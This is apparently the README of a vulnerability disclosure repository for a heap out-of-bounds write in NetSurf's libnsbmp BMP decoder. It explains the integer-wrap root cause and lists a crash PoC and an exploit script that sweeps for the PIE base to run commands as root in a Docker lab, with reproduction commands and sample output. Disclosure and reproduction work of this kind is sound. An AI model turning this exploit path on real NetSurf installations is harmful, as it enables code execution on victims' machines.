# NetSurf libnsbmp heap out-of-bounds write

## Vulnerability Overview

libnsbmp is the BMP decoder used by NetSurf. It computes the row stride in 32-bit unsigned arithmetic, so a BMP whose width is close to `INT32_MAX` makes the multiplication wrap and the decode loop writes pixels past the allocated buffer. The out-of-bounds writes overwrite graphics surface objects on the heap, which in the Debian i386 packages gives arbitrary command execution inside the browser process.

## Repository Layout

```text
.
├── README.md
├── docs/
│   ├── REPORT_ZH.md
│   ├── REPORT_EN.md
│   └── poc-trixie.png
└── poc/
    ├── docker-compose.yml
    ├── Dockerfile
    └── exp/
        ├── crash.py
        └── exp.py
```

| Path | Description |
| --- | --- |
| `docs/REPORT_ZH.md` | Chinese analysis report: overview, affected versions, root cause, exploitation analysis, remediation |
| `docs/REPORT_EN.md` | English analysis report |
| `poc/Dockerfile` | Debian i386 image with `netsurf-fb` and `python3` |
| `poc/docker-compose.yml` | Single-container compose file |
| `poc/exp/crash.py` | Minimal crash PoC: a 74-byte BMP that makes the decoder drop the process with SIGSEGV |
| `poc/exp/exp.py` | Payload generator, local HTTP server and PIE base sweep |

## Reproduction

The host only needs Docker; no 32-bit toolchain is required.

```sh
cd poc
docker compose up -d --build
docker compose exec target python3 /opt/poc/exp/exp.py
```

On a hit the script prints the PIE base and the output of the command:

```text
SUCCESS attempt=334 base=0x565a3000
uid=0(root) gid=0(root) groups=0(root)
```

Out-of-bounds write only (`netsurf-fb` terminates with SIGSEGV):

```sh
docker compose exec target python3 /opt/poc/exp/crash.py
```

```text
netsurf-fb exit=-11
```

Run a different command:

```sh
docker compose exec target python3 /opt/poc/exp/exp.py --cmd 'id > /tmp/win.txt'
```

The command must write `/tmp/win.txt`; the script uses that file as the hit marker. Clean up:

```sh
docker compose down -v
```
